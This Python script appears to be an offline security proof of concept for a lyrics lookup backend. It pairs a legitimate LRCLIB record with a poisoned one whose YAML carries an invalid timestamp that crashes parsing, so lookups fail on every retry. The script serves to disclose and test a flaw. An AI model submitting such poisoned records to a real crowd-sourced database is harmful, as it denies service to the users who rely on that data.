"""Security PoC (offline): one poisoned crowd-sourced LRCLIB record next to the legitimate one.

The attacker publishes a record with the same title/artist/duration and hasWordSync=true whose
`lyricsfile` YAML contains a scalar that PyYAML's SafeLoader turns into a ValueError (not a YAMLError):
an out-of-range timestamp (`2001-13-45`) or an int literal longer than 4300 digits.
Run: .venv/Scripts/python.exe -m security.poc.poc_poisoned_record
"""
from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from backend.lookup import lookup  # noqa: E402
from backend.models import Candidate  # noqa: E402

LRC = '[00:01.00] First line\n[00:05.00] Second line\n'
legit = Candidate(id=1, track_name='Starboy', artist_name='The Weeknd', album_name='Starboy', duration_s=230.0,
                  instrumental=False, plain_lyrics='First line\nSecond line', synced_lyrics=LRC, lyricsfile=None,
                  has_word_sync=False)
poison_yaml = 'meta: 2001-13-45\nlines:\n- text: First line\n  start_ms: 1000\n  words: [{text: First, start_ms: 1000}]\n'
poison = Candidate(id=666, track_name='Starboy', artist_name='The Weeknd', album_name='Starboy', duration_s=230.0,
                   instrumental=False, plain_lyrics='x', synced_lyrics=LRC, lyricsfile=poison_yaml, has_word_sync=True)


class Client:
    def __init__(self, rows):
        self.rows = rows

    def get(self, **kw):
        return [self.rows[0]]

    def search(self, **kw):
        return list(self.rows)


for label, rows in (('legit record only', [legit]), ('legit + poisoned word-sync record', [legit, poison])):
    try:
        out = lookup('The Weeknd', 'Starboy', 230000, 'Spotify.exe', Client(rows))
        print(f'{label:36} -> status={out.status} match={out.match}')
    except Exception as e:  # noqa: BLE001
        print(f'{label:36} -> lookup() RAISED {type(e).__name__}: {str(e)[:80]}  '
              f'(service._lyrics_job turns this into status=error + app.error LYRICS_LOOKUP_FAILED; not cached, '
              f'so every retry fails the same way)')
